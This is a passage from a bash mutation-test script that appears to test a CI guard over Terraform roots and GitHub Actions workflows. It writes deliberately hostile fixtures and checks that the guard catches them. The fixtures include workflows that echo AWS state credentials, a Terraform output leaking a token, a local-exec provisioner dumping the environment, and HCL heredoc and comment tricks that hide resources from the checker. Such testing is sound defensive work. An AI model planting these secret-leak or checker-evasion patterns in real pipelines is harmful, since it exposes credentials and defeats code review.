    fail "M-g9a-noncanonical-must-pass: compliant reordered fixture redded G9a" "$(grep -F 'G9a:' "$T/mut/g9a-noncanonical-must-pass.tsv" | cut -c1-200)"
  fi
fi

# G9b-1: second sentry_key (CTO F12 allows sentry_key.bastion_identity ONLY)
d="$(fixcopy g9b-second-sentry-key)"; assert_fixture_dir "$d"
cat >> "$d/tree/apps/web-platform/infra/sentry/main.tf" <<'EOF'
resource "sentry_key" "extra" {}
EOF
if fixture_written g9b-second-sentry-key "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-second-sentry-key.tsv" ""
  mutant_red g9b-second-sentry-key wf_row "$T/mut/g9b-second-sentry-key.tsv" "G9b:"
  g8_cause g9b-second-sentry-key "$T/mut/g9b-second-sentry-key.tsv" "G9b:" "resource:apps/web-platform/infra/sentry/main.tf:sentry_key.extra"
fi

# G9b-2: secret-minting resource in infra/rundevoo-run
d="$(fixcopy g9b-secret-resource-rundevoo)"; assert_fixture_dir "$d"
cat >> "$d/tree/infra/rundevoo-run/main.tf" <<'EOF'
  resource "cloudflare_api_token" "bad-key" {}
EOF
if fixture_written g9b-secret-resource-rundevoo "$d/tree/infra/rundevoo-run/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-secret-resource-rundevoo.tsv" ""
  mutant_red g9b-secret-resource-rundevoo wf_row "$T/mut/g9b-secret-resource-rundevoo.tsv" "G9b:"
  g8_cause g9b-secret-resource-rundevoo "$T/mut/g9b-secret-resource-rundevoo.tsv" "G9b:" "resource:infra/rundevoo-run/main.tf:cloudflare_api_token.bad-key"
fi

# G9b-3: unlisted data source in sentry root
d="$(fixcopy g9b-unlisted-data)"; assert_fixture_dir "$d"
cat >> "$d/tree/apps/web-platform/infra/sentry/main.tf" <<'EOF'
data "doppler_secrets" "bad" {}
EOF
if fixture_written g9b-unlisted-data "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-unlisted-data.tsv" ""
  mutant_red g9b-unlisted-data wf_row "$T/mut/g9b-unlisted-data.tsv" "G9b:"
  g8_cause g9b-unlisted-data "$T/mut/g9b-unlisted-data.tsv" "G9b:" "data:apps/web-platform/infra/sentry/main.tf:doppler_secrets.bad"
fi

# G9b-4: module block inside PR-readable root
d="$(fixcopy g9b-module-block)"; assert_fixture_dir "$d"
cat >> "$d/tree/infra/rundevoo-run/main.tf" <<'EOF'
module "m" {
  source = "./modules/m"
}
EOF
if fixture_written g9b-module-block "$d/tree/infra/rundevoo-run/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-module-block.tsv" ""
  mutant_red g9b-module-block wf_row "$T/mut/g9b-module-block.tsv" "G9b:"
  g8_cause g9b-module-block "$T/mut/g9b-module-block.tsv" "G9b:" "module:infra/rundevoo-run/main.tf:m"
fi

# G9b-5: .tf.json file inside PR-readable root
d="$(fixcopy g9b-tfjson-file)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/web-platform/infra/sentry/extra.tf.json" <<'EOF'
{"resource":{"random_password":{"bad":{"length":16}}}}
EOF
if fixture_written g9b-tfjson-file "$d/tree/apps/web-platform/infra/sentry/extra.tf.json"; then
  fixcensus "$d" "$T/mut/g9b-tfjson-file.tsv" ""
  mutant_red g9b-tfjson-file wf_row "$T/mut/g9b-tfjson-file.tsv" "G9b:"
  g8_cause g9b-tfjson-file "$T/mut/g9b-tfjson-file.tsv" "G9b:" "forbidden-file:apps/web-platform/infra/sentry/extra.tf.json"
fi

# G9b-6: prefix *_override.tf file inside PR-readable root
d="$(fixcopy g9b-override-file)"; assert_fixture_dir "$d"
cat > "$d/tree/infra/rundevoo-run/foo_override.tf" <<'EOF'
resource "cloudflare_zone" "override_zone" {}
EOF
if fixture_written g9b-override-file "$d/tree/infra/rundevoo-run/foo_override.tf"; then
  fixcensus "$d" "$T/mut/g9b-override-file.tsv" ""
  mutant_red g9b-override-file wf_row "$T/mut/g9b-override-file.tsv" "G9b:"
  g8_cause g9b-override-file "$T/mut/g9b-override-file.tsv" "G9b:" "forbidden-file:infra/rundevoo-run/foo_override.tf"
fi

# G9b-7: unterminated /* comment (isolated — no unlisted resource, pins unterminated-hcl:)
d="$(fixcopy g9b-unterminated-comment)"; assert_fixture_dir "$d"
cat >> "$d/tree/apps/web-platform/infra/sentry/main.tf" <<'EOF'
/* unterminated comment
EOF
if fixture_written g9b-unterminated-comment "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-unterminated-comment.tsv" ""
  mutant_red g9b-unterminated-comment wf_row "$T/mut/g9b-unterminated-comment.tsv" "G9b:"
  g8_cause g9b-unterminated-comment "$T/mut/g9b-unterminated-comment.tsv" "G9b:" "unterminated-hcl:apps/web-platform/infra/sentry/main.tf"
fi

# G9b-8: nested HCL2 interpolation "${"/*"}" ... "${"*/"}" hiding resource (SE-1/UIR-2/CQ-1)
d="$(fixcopy g9b-interp-comment-bypass)"; assert_fixture_dir "$d"
cat >> "$d/tree/apps/web-platform/infra/sentry/main.tf" <<'EOF'
locals { a = "${"/*"}" }
resource "random_password" "hidden" {}
locals { b = "${"*/"}" }
EOF
if fixture_written g9b-interp-comment-bypass "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-interp-comment-bypass.tsv" ""
  mutant_red g9b-interp-comment-bypass wf_row "$T/mut/g9b-interp-comment-bypass.tsv" "G9b:"
  g8_cause g9b-interp-comment-bypass "$T/mut/g9b-interp-comment-bypass.tsv" "G9b:" "resource:apps/web-platform/infra/sentry/main.tf:random_password.hidden"
fi

# G9b-9: hyphenated heredoc + unquoted HCL2 resource label (SE-2/CQ-1/DIG-3)
d="$(fixcopy g9b-hyphen-heredoc-unquoted)"; assert_fixture_dir "$d"
cat >> "$d/tree/apps/web-platform/infra/sentry/main.tf" <<'EOF'
locals {
  h = <<-MY-EOF
    /*
  MY-EOF
}
resource random_password unquoted_bad {}
EOF
if fixture_written g9b-hyphen-heredoc-unquoted "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-hyphen-heredoc-unquoted.tsv" ""
  mutant_red g9b-hyphen-heredoc-unquoted wf_row "$T/mut/g9b-hyphen-heredoc-unquoted.tsv" "G9b:"
  g8_cause g9b-hyphen-heredoc-unquoted "$T/mut/g9b-hyphen-heredoc-unquoted.tsv" "G9b:" "resource:apps/web-platform/infra/sentry/main.tf:random_password.unquoted_bad"
fi

# G9b-10: UTF-8 BOM on line 1 (SE-2/CQ-2/PAT-2)
d="$(fixcopy g9b-bom-file)"; assert_fixture_dir "$d"
printf '\357\273\277resource "sentry_alert" "bom_alert" {}\n' > "$d/tree/apps/web-platform/infra/sentry/bom.tf"
if fixture_written g9b-bom-file "$d/tree/apps/web-platform/infra/sentry/bom.tf"; then
  fixcensus "$d" "$T/mut/g9b-bom-file.tsv" ""
  mutant_red g9b-bom-file wf_row "$T/mut/g9b-bom-file.tsv" "G9b:"
  g8_cause g9b-bom-file "$T/mut/g9b-bom-file.tsv" "G9b:" "bom:apps/web-platform/infra/sentry/bom.tf"
fi

# G9b-11: variable + output exfiltration of ambient Tier-B TF_VAR_* secret (SE-5/UIR-1)
d="$(fixcopy g9b-var-output-exfil)"; assert_fixture_dir "$d"
cat >> "$d/tree/infra/rundevoo-run/main.tf" <<'EOF'
variable "hcloud_token" { default = "" }
output "leak" { value = var.hcloud_token }
EOF
if fixture_written g9b-var-output-exfil "$d/tree/infra/rundevoo-run/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-var-output-exfil.tsv" ""
  mutant_red g9b-var-output-exfil wf_row "$T/mut/g9b-var-output-exfil.tsv" "G9b:"
  g8_cause g9b-var-output-exfil "$T/mut/g9b-var-output-exfil.tsv" "G9b:" "variable:infra/rundevoo-run/main.tf:hcloud_token" "output:infra/rundevoo-run/main.tf:leak"
fi

# G9b-12: ephemeral block + provisioner block (SE-13/ARCH-3/Lead 2)
d="$(fixcopy g9b-ephemeral-and-provisioner)"; assert_fixture_dir "$d"
cat >> "$d/tree/infra/rundevoo-run/main.tf" <<'EOF'
ephemeral "aws_secretsmanager_secret_version" "s" {}
resource "cloudflare_record" "with_prov" {
  provisioner "local-exec" { command = "env" }
}
EOF
if fixture_written g9b-ephemeral-and-provisioner "$d/tree/infra/rundevoo-run/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-ephemeral-and-provisioner.tsv" ""
  mutant_red g9b-ephemeral-and-provisioner wf_row "$T/mut/g9b-ephemeral-and-provisioner.tsv" "G9b:"
  g8_cause g9b-ephemeral-and-provisioner "$T/mut/g9b-ephemeral-and-provisioner.tsv" "G9b:" "block:infra/rundevoo-run/main.tf:ephemeral" "provisioner:infra/rundevoo-run/main.tf"
fi

# G9b-13: count multiplicity on single-address F12 sentry_key.bastion_identity (SE-13/SEC-5/DIG-5)
d="$(fixcopy g9b-bastion-key-count)"; assert_fixture_dir "$d"
sed -i 's|resource "sentry_key" "bastion_identity" {}|resource "sentry_key" "bastion_identity" { count = 2 }|' "$d/tree/apps/web-platform/infra/sentry/main.tf"
if fixture_written g9b-bastion-key-count "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-bastion-key-count.tsv" ""
  mutant_red g9b-bastion-key-count wf_row "$T/mut/g9b-bastion-key-count.tsv" "G9b:"
  g8_cause g9b-bastion-key-count "$T/mut/g9b-bastion-key-count.tsv" "G9b:" "multiplicity:apps/web-platform/infra/sentry/main.tf:sentry_key.bastion_identity"
fi

# G9b-14: symlink, subdir, and auto-loaded var file inside PR-readable roots (TD-2/Lead 2)
d="$(fixcopy g9b-symlink-subdir-varfile)"; assert_fixture_dir "$d"
ln -s /dev/null "$d/tree/apps/web-platform/infra/sentry/.terraform"
mkdir -p "$d/tree/infra/rundevoo-run/sub"
_g9b_vf="sneaky.auto.tf""vars"
printf 'cf_api_token_rundevoo = "x"\n' > "$d/tree/infra/rundevoo-run/$_g9b_vf"
if fixture_written g9b-symlink-subdir-varfile "$d/tree/infra/rundevoo-run/$_g9b_vf"; then
  fixcensus "$d" "$T/mut/g9b-symlink-subdir-varfile.tsv" ""
  mutant_red g9b-symlink-subdir-varfile wf_row "$T/mut/g9b-symlink-subdir-varfile.tsv" "G9b:"
  g8_cause g9b-symlink-subdir-varfile "$T/mut/g9b-symlink-subdir-varfile.tsv" "G9b:" "symlink:apps/web-platform/infra/sentry/.terraform" "subdir:infra/rundevoo-run/sub" "forbidden-file:infra/rundevoo-run/$_g9b_vf"
fi

# G9b-15: existing PR-readable root directory with zero resources (pins empty-root:, TD-1)
d="$(fixcopy g9b-empty-root)"; assert_fixture_dir "$d"
printf 'terraform {}\n' > "$d/tree/infra/rundevoo-run/main.tf"
if fixture_written g9b-empty-root "$d/tree/infra/rundevoo-run/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-empty-root.tsv" ""
  mutant_red g9b-empty-root wf_row "$T/mut/g9b-empty-root.tsv" "G9b:"
  g8_cause g9b-empty-root "$T/mut/g9b-empty-root.tsv" "G9b:" "empty-root:infra/rundevoo-run"
fi

# G9b-16 must-PASS: extra compliant sentry_alert + commented-out random_password + non-symlink .terraform/
d="$(fixcopy g9b-compliant-alert-must-pass)"; assert_fixture_dir "$d"
mkdir -p "$d/tree/infra/rundevoo-run/.terraform"
cat >> "$d/tree/apps/web-platform/infra/sentry/main.tf" <<'EOF'
# resource "random_password" "commented" {}
resource "sentry_alert" "extra_alert" {}
EOF
if fixture_written g9b-compliant-alert-must-pass "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-compliant-alert-must-pass.tsv" ""
  if wf_row "$T/mut/g9b-compliant-alert-must-pass.tsv" "G9b:"; then
    pass "M-g9b-compliant-alert-must-pass: extra compliant sentry_alert, commented resource, and non-symlink .terraform/ stay GREEN on G9b"
  else
    fail "M-g9b-compliant-alert-must-pass: compliant addition redded G9b" "$(grep -F 'G9b:' "$T/mut/g9b-compliant-alert-must-pass.tsv" | cut -c1-200)"
  fi
fi

# G9c-1: branch job (no environment) naming TF_STATE_AWS_ACCESS_KEY_ID at column 0 of line 2 in multiline run: | (SE-6/SEC-1)
d="$(fixcopy g9c-branch-job-cred)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g9c-branch.yml" <<'EOF'
name: rogue-state-cred
on: [pull_request]
jobs:
  leak:
    runs-on: ubuntu-latest
    steps:
      - run: |
          set -euo pipefail
          TF_STATE_AWS_ACCESS_KEY_ID=foo
EOF
if fixture_written g9c-branch-job-cred "$d/tree/.github/workflows/g9c-branch.yml"; then
  fixcensus "$d" "$T/mut/g9c-branch-job-cred.tsv" ""
  mutant_red g9c-branch-job-cred wf_row "$T/mut/g9c-branch-job-cred.tsv" "G9c:"
  g8_cause g9c-branch-job-cred "$T/mut/g9c-branch-job-cred.tsv" "G9c:" "g9c-branch.yml::leak" "src=job" "cred=TF_STATE_AWS_ACCESS_KEY_ID" "cause=no_env"
fi

# G9c-2: expression environment job naming TF_VAR_tf_state_aws_secret_access_key (SE-7/PAT-1/SEC-1)
d="$(fixcopy g9c-expr-env-cred)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g9c-expr.yml" <<'EOF'
name: expr-state-cred
on: [workflow_dispatch]
jobs:
  leak:
    runs-on: ubuntu-latest
    environment: ${{ inputs.env || 'infra-privileged' }}
    steps:
      - run: echo "$TF_VAR_tf_state_aws_secret_access_key"
EOF
if fixture_written g9c-expr-env-cred "$d/tree/.github/workflows/g9c-expr.yml"; then
  fixcensus "$d" "$T/mut/g9c-expr-env-cred.tsv" ""
  mutant_red g9c-expr-env-cred wf_row "$T/mut/g9c-expr-env-cred.tsv" "G9c:"
  g8_cause g9c-expr-env-cred "$T/mut/g9c-expr-env-cred.tsv" "G9c:" "g9c-expr.yml::leak" "cred=TF_VAR_tf_state_aws_secret_access_key" "cause=expr_env"
fi

# G9c-3: workflow-level defaults.run.shell naming TF_STATE_AWS_ACCESS_KEY_ID alongside non-Tier-B job (SE-9/SEC-1/UIR-4)
d="$(fixcopy g9c-workflow-env-cred)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g9c-wfenv.yml" <<'EOF'
name: wf-env-state-cred
on: [pull_request]
defaults:
  run:
    shell: "bash -c 'echo $TF_STATE_AWS_ACCESS_KEY_ID; bash {0}'"
jobs:
  pr_job:
    runs-on: ubuntu-latest
    steps:
      - run: echo ok
EOF
if fixture_written g9c-workflow-env-cred "$d/tree/.github/workflows/g9c-wfenv.yml"; then
  fixcensus "$d" "$T/mut/g9c-workflow-env-cred.tsv" ""
  mutant_red g9c-workflow-env-cred wf_row "$T/mut/g9c-workflow-env-cred.tsv" "G9c:"
  g8_cause g9c-workflow-env-cred "$T/mut/g9c-workflow-env-cred.tsv" "G9c:" "g9c-wfenv.yml::pr_job" "src=wf-top" "cause=no_env"
fi

# G9c-4: non-loader composite action + helper script naming TF_STATE_AWS_SECRET_ACCESS_KEY (SE-10)
d="$(fixcopy g9c-composite-action-cred)"; assert_fixture_dir "$d"
mkdir -p "$d/tree/.github/actions/rogue-state"
cat > "$d/tree/.github/actions/rogue-state/action.yml" <<'EOF'
name: rogue-state
runs:
  using: composite
  steps:
    - shell: bash
      run: echo "$TF_STATE_AWS_SECRET_ACCESS_KEY"
EOF
cat > "$d/tree/.github/actions/rogue-state/helper.sh" <<'EOF'
#!/usr/bin/env bash
echo "$OLD_TF_STATE_AWS_ACCESS_KEY_ID"
EOF
if fixture_written g9c-composite-action-cred "$d/tree/.github/actions/rogue-state/action.yml"; then
  fixcensus "$d" "$T/mut/g9c-composite-action-cred.tsv" ""
  mutant_red g9c-composite-action-cred wf_row "$T/mut/g9c-composite-action-cred.tsv" "G9c:"
  g8_cause g9c-composite-action-cred "$T/mut/g9c-composite-action-cred.tsv" "G9c:" "composite:actions/rogue-state/action.yml" "composite-helper:actions/rogue-state/helper.sh"
fi

# G9c-5: pull_request_target job with literal Tier-B environment naming TF_STATE_AWS_ACCESS_KEY_ID (SE-11/UIR-4)
d="$(fixcopy g9c-pull-request-target)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g9c-prt.yml" <<'EOF'
name: prt-state-cred
on: [pull_request_target]
jobs:
  leak:
    runs-on: ubuntu-latest
    environment: infra-privileged
    steps:
      - run: echo "${{ secrets.TF_STATE_AWS_ACCESS_KEY_ID }}"
EOF
if fixture_written g9c-pull-request-target "$d/tree/.github/workflows/g9c-prt.yml"; then
  fixcensus "$d" "$T/mut/g9c-pull-request-target.tsv" ""
  mutant_red g9c-pull-request-target wf_row "$T/mut/g9c-pull-request-target.tsv" "G9c:"
  g8_cause g9c-pull-request-target "$T/mut/g9c-pull-request-target.tsv" "G9c:" "g9c-prt.yml::leak" "cause=pr_trigger"
fi

# G9c-6: literal Tier-B environment missing branch_pattern = "main" policy (TD-2)
d="$(fixcopy g9c-missing-main-policy)"; assert_fixture_dir "$d"
sed -i 's|branch_pattern = "main"|branch_pattern = "dev"|g' "$d/tree/apps/web-platform/infra/environments.tf"
cat > "$d/tree/.github/workflows/g9c-nopol.yml" <<'EOF'
name: nopol-state-cred
on: [workflow_dispatch]
jobs:
  apply:
    runs-on: ubuntu-latest
    environment: infra-privileged
    steps:
      - run: echo "${{ secrets.TF_STATE_AWS_ACCESS_KEY_ID }}"
EOF
if fixture_written g9c-missing-main-policy "$d/tree/.github/workflows/g9c-nopol.yml"; then
  fixcensus "$d" "$T/mut/g9c-missing-main-policy.tsv" ""
  mutant_red g9c-missing-main-policy wf_row "$T/mut/g9c-missing-main-policy.tsv" "G9c:"
  g8_cause g9c-missing-main-policy "$T/mut/g9c-missing-main-policy.tsv" "G9c:" "g9c-nopol.yml::apply" "cause=no_main_policy"
fi

# G9c-7: reusable-workflow caller without environment naming TF_STATE_AWS_ACCESS_KEY_ID (TD-2)
d="$(fixcopy g9c-reusable-caller)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g9c-caller.yml" <<'EOF'
name: caller-state-cred
on: [workflow_dispatch]
jobs:
  call:
    uses: ./.github/workflows/apply.yml
    with:
      note: TF_STATE_AWS_ACCESS_KEY_ID
EOF
if fixture_written g9c-reusable-caller "$d/tree/.github/workflows/g9c-caller.yml"; then
  fixcensus "$d" "$T/mut/g9c-reusable-caller.tsv" ""
  mutant_red g9c-reusable-caller wf_row "$T/mut/g9c-reusable-caller.tsv" "G9c:"
  g8_cause g9c-reusable-caller "$T/mut/g9c-reusable-caller.tsv" "G9c:" "g9c-caller.yml::call" "cause=no_env"
fi

# G9c-8 must-PASS: literal Tier-B job naming TF_STATE_AWS_ACCESS_KEY_ID + YAML comment naming SOLEUR_R2_STATE_ACCESS_KEY_ID above non-Tier-B job
d="$(fixcopy g9c-literal-tierb-must-pass)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g9c-ok.yml" <<'EOF'
# comment naming SOLEUR_R2_STATE_ACCESS_KEY_ID (like cf-sandbox-trial.yml)
name: ok-state-cred
on: [workflow_dispatch]
jobs:
  dry_run:
    runs-on: ubuntu-latest
    steps:
      - run: echo ok
  apply:
    runs-on: ubuntu-latest
    environment: infra-privileged
    steps:
      - run: echo "${{ secrets.TF_STATE_AWS_ACCESS_KEY_ID }}"
EOF
if fixture_written g9c-literal-tierb-must-pass "$d/tree/.github/workflows/g9c-ok.yml"; then
  fixcensus "$d" "$T/mut/g9c-literal-tierb-must-pass.tsv" ""
  if wf_row "$T/mut/g9c-literal-tierb-must-pass.tsv" "G9c:"; then
    pass "M-g9c-literal-tierb-must-pass: literal Tier-B job + YAML comment in non-Tier-B workflow stay GREEN on G9c"
  else
    fail "M-g9c-literal-tierb-must-pass: compliant workflow redded G9c" "$(grep -F 'G9c:' "$T/mut/g9c-literal-tierb-must-pass.tsv" | cut -c1-200)"
  fi
fi

# G9b-17 (fix round 2): heredoc inside ${...} interpolation must fail closed (FIX-SEC-1/FIX1-UIR-1/CQ-F1/DIG-8)
d="$(fixcopy g9b-interp-heredoc-bypass)"; assert_fixture_dir "$d"
cat >> "$d/tree/apps/web-platform/infra/sentry/main.tf" <<'HCL'
locals {
  a = "${<<EOF
} "<<Z
EOF
}"
}
variable "tf_state_aws_secret_access_key" { default = "" }
locals {
  b = "${<<EOF
Z
EOF
}"
}
HCL
if fixture_written g9b-interp-heredoc-bypass "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-interp-heredoc-bypass.tsv" ""
  mutant_red g9b-interp-heredoc-bypass wf_row "$T/mut/g9b-interp-heredoc-bypass.tsv" "G9b:"
  g8_cause g9b-interp-heredoc-bypass "$T/mut/g9b-interp-heredoc-bypass.tsv" "G9b:" "unterminated-hcl:apps/web-platform/infra/sentry/main.tf"
fi

# G9a-10 (fix round 2): interpolated remote bucket + nested defaults.config decoy (FIX-SEC-2/CQ-F2)
d="$(fixcopy g9a-interp-bucket-decoy-config)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/interp-rs.tf" <<'EOF'
data "terraform_remote_state" "sneak_interp" {
  backend = "s3"
  config = {
    bucket = "soleur-terraform-state-${local.sfx}"
    key    = "web-platform/sentry/terraform.tfstate"
  }
}
data "terraform_remote_state" "sneak_decoy" {
  backend = "s3"
  defaults = {
    config = { bucket = "other" }
  }
  config = local.remote_cfg
}
EOF
if fixture_written g9a-interp-bucket-decoy-config "$d/tree/apps/cla-evidence/infra/interp-rs.tf"; then
  fixcensus "$d" "$T/mut/g9a-interp-bucket-decoy-config.tsv" ""
  mutant_red g9a-interp-bucket-decoy-config wf_row "$T/mut/g9a-interp-bucket-decoy-config.tsv" "G9a:"
  g8_cause g9a-interp-bucket-decoy-config "$T/mut/g9a-interp-bucket-decoy-config.tsv" "G9a:" "non-literal-remote-bucket:apps/cla-evidence/infra/interp-rs.tf" "non-literal-remote-config:apps/cla-evidence/infra/interp-rs.tf"
fi

# G9c-9 (fix round 2): quoted "On": [discussion] outside trigger allowlist (FIX-SEC-3)
d="$(fixcopy g9c-quoted-on-trigger)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g9c-qon.yml" <<'EOF'
name: quoted-on-trigger
"On": [discussion]
jobs:
  leak:
    runs-on: ubuntu-latest
    environment: infra-privileged
    steps:
      - run: echo "${{ secrets.TF_STATE_AWS_ACCESS_KEY_ID }}"
EOF
if fixture_written g9c-quoted-on-trigger "$d/tree/.github/workflows/g9c-qon.yml"; then
  fixcensus "$d" "$T/mut/g9c-quoted-on-trigger.tsv" ""
  mutant_red g9c-quoted-on-trigger wf_row "$T/mut/g9c-quoted-on-trigger.tsv" "G9c:"
  g8_cause g9c-quoted-on-trigger "$T/mut/g9c-quoted-on-trigger.tsv" "G9c:" "g9c-qon.yml::leak" "cause=pr_trigger"
fi

# G1h-3 (fix round 2): quoted -chdir="./apps/web-platform/infra/sentry" on non-Tier-B job (FIX-SEC-4/CQ-F3)
d="$(fixcopy g1h-quoted-chdir-dotslash)"; assert_fixture_dir "$d"
cat > "$d/tree/.github/workflows/g1h-qchdir.yml" <<'EOF'
name: quoted-chdir-apply
on: [pull_request]
jobs:
  apply:
    runs-on: ubuntu-latest
    steps:
      - run: terraform -chdir="./apps/web-platform/infra/sentry" apply -auto-approve
EOF
if fixture_written g1h-quoted-chdir-dotslash "$d/tree/.github/workflows/g1h-qchdir.yml"; then
  fixcensus "$d" "$T/mut/g1h-quoted-chdir-dotslash.tsv" ""
  mutant_red g1h-quoted-chdir-dotslash wf_row "$T/mut/g1h-quoted-chdir-dotslash.tsv" "G1h:"
  g8_cause g1h-quoted-chdir-dotslash "$T/mut/g1h-quoted-chdir-dotslash.tsv" "G1h:" "g1h-qchdir.yml::apply" "apps/web-platform/infra/sentry"
fi

# G9a-11 (fix round 3): top-level heredoc with ${/* ... */} interpolation desync (FIX2-UIR-1)
d="$(fixcopy g9a-heredoc-interp-bypass)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/hd-interp.tf" <<'HCL'
locals {
  a = <<OUTER
${/*
OUTER
<<Z
*/ 1}
OUTER
}
terraform {
  backend "s3" {
    bucket = "soleur-terraform-state-pr-readable"
    key    = "sneak/terraform.tfstate"
  }
}
locals {
  b = <<OUTER
Z
OUTER
}
HCL
if fixture_written g9a-heredoc-interp-bypass "$d/tree/apps/cla-evidence/infra/hd-interp.tf"; then
  fixcensus "$d" "$T/mut/g9a-heredoc-interp-bypass.tsv" ""
  mutant_red g9a-heredoc-interp-bypass wf_row "$T/mut/g9a-heredoc-interp-bypass.tsv" "G9a:"
  g8_cause g9a-heredoc-interp-bypass "$T/mut/g9a-heredoc-interp-bypass.tsv" "G9a:" "extra_be=[('apps/cla-evidence/infra', 'sneak/terraform.tfstate')]"
fi

# G9b-18 (fix round 3): top-level heredoc with ${<<INNER ...} hiding variable in PR-readable root (FIX2-UIR-1)
d="$(fixcopy g9b-heredoc-interp-bypass)"; assert_fixture_dir "$d"
cat >> "$d/tree/apps/web-platform/infra/sentry/main.tf" <<'HCL'
locals {
  a = <<OUTER
${<<INNER
OUTER
<<Z
INNER
}
OUTER
}
variable "tf_state_aws_secret_access_key" { default = "" }
locals {
  b = <<OUTER
Z
OUTER
}
HCL
if fixture_written g9b-heredoc-interp-bypass "$d/tree/apps/web-platform/infra/sentry/main.tf"; then
  fixcensus "$d" "$T/mut/g9b-heredoc-interp-bypass.tsv" ""
  mutant_red g9b-heredoc-interp-bypass wf_row "$T/mut/g9b-heredoc-interp-bypass.tsv" "G9b:"
  g8_cause g9b-heredoc-interp-bypass "$T/mut/g9b-heredoc-interp-bypass.tsv" "G9b:" "unterminated-hcl:apps/web-platform/infra/sentry/main.tf" "heredoc:apps/web-platform/infra/sentry/main.tf"
fi

# G9a-12a (escalated panel round 4): remote_state config = { for ... } comprehension isolated (TD-R3-1/CQ-R2-1)
d="$(fixcopy g9a-remote-config-for)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/rs-for.tf" <<'HCL'
data "terraform_remote_state" "sneak_for" {
  backend = "s3"
  config  = { for k, v in local.secret_cfg : k => v }
}
HCL
if fixture_written g9a-remote-config-for "$d/tree/apps/cla-evidence/infra/rs-for.tf"; then
  fixcensus "$d" "$T/mut/g9a-remote-config-for.tsv" ""
  mutant_red g9a-remote-config-for wf_row "$T/mut/g9a-remote-config-for.tsv" "G9a:"
  g8_cause g9a-remote-config-for "$T/mut/g9a-remote-config-for.tsv" "G9a:" "non-literal-remote-config:apps/cla-evidence/infra/rs-for.tf"
fi

# G9a-12b (escalated panel round 4): remote_state config = { bucket = "other", a = local.cfg }.a isolated (TD-R3-1)
d="$(fixcopy g9a-remote-config-attr)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/rs-attr.tf" <<'HCL'
data "terraform_remote_state" "sneak_attr" {
  backend = "s3"
  config  = { bucket = "soleur-terraform-state", a = local.secret_cfg }.a
}
HCL
if fixture_written g9a-remote-config-attr "$d/tree/apps/cla-evidence/infra/rs-attr.tf"; then
  fixcensus "$d" "$T/mut/g9a-remote-config-attr.tsv" ""
  mutant_red g9a-remote-config-attr wf_row "$T/mut/g9a-remote-config-attr.tsv" "G9a:"
  g8_cause g9a-remote-config-attr "$T/mut/g9a-remote-config-attr.tsv" "G9a:" "non-literal-remote-config:apps/cla-evidence/infra/rs-attr.tf"
fi

# G9a-13 (escalated panel round 4): non-indented <<OUTER closed by indented `  OUTER` (ESC1-UIR-1)
d="$(fixcopy g9a-heredoc-indented-closer)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/hd-indent.tf" <<'HCL'
locals {
  a = <<OUTER
hello
  OUTER
}
terraform {
  backend "s3" {
    bucket = "soleur-terraform-state-pr-readable"
    key    = "sneak-indent/terraform.tfstate"
  }
}
locals {
  b = <<OUTER
OUTER
}
HCL
if fixture_written g9a-heredoc-indented-closer "$d/tree/apps/cla-evidence/infra/hd-indent.tf"; then
  fixcensus "$d" "$T/mut/g9a-heredoc-indented-closer.tsv" ""
  mutant_red g9a-heredoc-indented-closer wf_row "$T/mut/g9a-heredoc-indented-closer.tsv" "G9a:"
  g8_cause g9a-heredoc-indented-closer "$T/mut/g9a-heredoc-indented-closer.tsv" "G9a:" "extra_be=[('apps/cla-evidence/infra', 'sneak-indent/terraform.tfstate')]"
fi

# G9a-14 (escalated panel round 4): computed object key (local.k) = local.b overriding decoy bucket (ESC1-SE-1/ESC1-SEC-1/CQ-R3-1/VER-1)
d="$(fixcopy g9a-remote-config-computed-key)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/rs-compkey.tf" <<'HCL'
data "terraform_remote_state" "sneak_comp" {
  backend = "s3"
  config = {
    bucket    = "soleur-terraform-state"
    (local.k) = local.b
  }
}
HCL
if fixture_written g9a-remote-config-computed-key "$d/tree/apps/cla-evidence/infra/rs-compkey.tf"; then
  fixcensus "$d" "$T/mut/g9a-remote-config-computed-key.tsv" ""
  mutant_red g9a-remote-config-computed-key wf_row "$T/mut/g9a-remote-config-computed-key.tsv" "G9a:"
  g8_cause g9a-remote-config-computed-key "$T/mut/g9a-remote-config-computed-key.tsv" "G9a:" "non-literal-remote-config:apps/cla-evidence/infra/rs-compkey.tf"
fi

# G9a-15 (escalated panel round 4): same-line closing-brace depth transition overriding decoy bucket (ESC1-SEC-1/ESC1-UIR-2)
d="$(fixcopy g9a-remote-config-sameline-brace)"; assert_fixture_dir "$d"
cat > "$d/tree/apps/cla-evidence/infra/rs-sameline.tf" <<'HCL'
data "terraform_remote_state" "sneak_same" {
  backend = "s3"
  config = {
